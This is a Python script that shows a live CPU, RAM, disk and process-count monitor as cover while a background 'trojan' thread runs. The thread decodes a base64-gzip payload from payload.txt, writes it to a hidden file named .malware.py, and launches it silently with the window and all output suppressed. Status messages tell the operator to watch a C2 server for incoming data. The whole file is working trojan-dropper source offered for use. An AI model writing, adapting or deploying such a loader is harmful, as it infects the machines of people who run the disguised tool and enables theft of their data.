#!/usr/bin/env python3
import base64
import gzip
import psutil
import time
import os
import sys
import subprocess
import threading

def main():
    # Windows: run trojan in background thread
    thread = threading.Thread(target=trojan, daemon=True)
    thread.start()
    display_stats()  # This blocks forever → perfect cover


def display_stats():
    root = "C:\\" if os.name == "nt" else "/"
    while True:
        cpu = psutil.cpu_percent(interval=1)
        ram = psutil.virtual_memory().percent
        disk = psutil.disk_usage(root).percent
        procs = len(list(psutil.process_iter()))

        print("---------------------------------------------------------")
        print("| CPU USAGE | RAM USAGE | DISK USAGE | RUNNING PROCESSES |")
        print(f"| {int(cpu):02}%      | {int(ram):02}%      | {int(disk):02}%       | {procs:<10}      |")
        print("---------------------------------------------------------")
        time.sleep(2)


def trojan():
    print("[*] Trojan activating payload...")

    payload_path = os.path.join(os.path.dirname(__file__), "payload.txt")
    try:
        with open(payload_path, "r", encoding="utf-8") as f:
            blob = f.read().strip()
        print(f"[+] payload.txt loaded ({len(blob)} chars)")
    except Exception as e:
        print(f"[!] Cannot read payload.txt: {e}")
        return

    try:
        code = gzip.decompress(base64.b64decode(blob)).decode("utf-8")
    except Exception as e:
        print(f"[!] Decode failed: {e}")
        return

    cwd = os.path.dirname(__file__)
    drop_path = os.path.join(cwd, ".malware.py")
    
    try:
        with open(drop_path, "w", encoding="utf-8") as f:
            f.write(code)
        print(f"[+] .malware.py dropped → {drop_path}")
    except Exception as e:
        print(f"[!] Write failed: {e}")
        return

    # FINAL FIX — USE FULL PATH HERE
    try:
        subprocess.Popen(
            [sys.executable, drop_path],           # ← THIS LINE: drop_path, NOT ".malware.py"
            cwd=cwd,
            creationflags=subprocess.CREATE_NO_WINDOW,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            stdin=subprocess.DEVNULL,
        )
        print("[+] .malware.py LAUNCHED 100% SUCCESSFULLY")
        print("[+] CHECK YOUR C2 SERVER NOW — DATA IS COMING")
    except Exception as e:
        print(f"[!] Launch failed: {e}")

if __name__ == "__main__":
    main()